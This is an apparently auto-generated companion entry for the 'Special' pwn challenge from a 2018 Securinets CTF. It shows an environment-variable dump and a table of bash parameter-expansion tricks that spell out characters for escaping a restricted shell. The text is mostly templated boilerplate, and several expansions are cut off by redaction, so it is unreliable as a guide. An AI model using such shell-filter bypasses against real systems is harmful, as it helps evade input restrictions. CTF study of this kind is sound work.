# Special (Pwn)

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-BE137B655A7459EC`
> Repository: p4-team/ctf
> Original path: 2018-03-24-securinets/pwn_special/README.md
> Source: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-03-24-securinets/pwn_special/README.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `general`
**Platform:** 2018 03 24 Securinets
**Difficulty:** 

## Description

Public 2018 03 24 securinets write-up for Special (Pwn).

## Concept

Public 2018 03 24 securinets write-up for Special (Pwn).

## Objective

Reproduce the documented solution for Special (Pwn) and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- Documented command 1
- Documented command 2

## Phases

### analysis: Documented command 1

Run the documented command 1 and inspect its output.

Documented artifact:
declare -x A="T"
declare -x AB="HI"
declare -x ABC="ISN"
declare -x ABCD="OTTH"
declare -x ABCDE="EFLAG"
declare -x ABCDEF="BUTMAY"
declare -x ABCDEFG="BEITCAN"
declare -x ABCDEFGH="HELPGETT"
declare -x ABCDEFGHI="INGFLAG:D"
declare -x OLDPWD
declare -x PWD=<REDACTED_SECRET>"
declare -x SHELL=""
declare -x SHLVL="1"
declare -x _="export"

### exploitation: Documented command 2

Run the documented command 2 and inspect its output.

Documented artifact:
slash -> ${PWD:<REDACTED_SECRET>
h -> ${-::$SHLVL}
a -> ${PWD:<REDACTED_SECRET>
i -> ${PWD:<REDACTED_SECRET>
e -> ${_:$#:$SHLVL}
x -> ${_:$SHLVL:$SHLVL}

## Source

- Repository: `p4-team/ctf`
- Path: `2018-03-24-securinets/pwn_special/README.md`
- Commit: `d7862e2c995fb04599a71f601d3fdababf52934b`
- URL: https://github.com/p4-team/ctf/blob/d7862e2c995fb04599a71f601d3fdababf52934b/2018-03-24-securinets/pwn_special/README.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
